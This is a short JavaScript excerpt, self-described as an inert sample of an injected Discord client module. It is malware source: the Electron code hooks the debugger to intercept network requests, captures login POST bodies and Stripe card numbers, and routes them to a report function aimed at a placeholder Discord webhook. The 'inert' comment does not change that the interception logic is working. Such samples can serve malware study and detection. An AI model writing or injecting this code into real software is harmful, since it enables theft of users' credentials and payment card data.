// Inert excerpt of an injected Discord client module. No endpoint is live.
const { BrowserWindow } = require('electron');
const HOOK = 'https://discord.com/api/webhooks/100000000000000001/EXAMPLE';

function watch(win) {
  win.webContents.debugger.on('message', (_e, method, p) => {
    if (method !== 'Network.requestWillBeSent') return;
    const body = p.request.postData;
    if (/\/auth\/login$/.test(p.request.url)) report(body);
    if (p.request.url.includes('api.stripe.com/v1/tokens')) {
      report(new URLSearchParams(body).get('card[number]'));
    }
  });
}
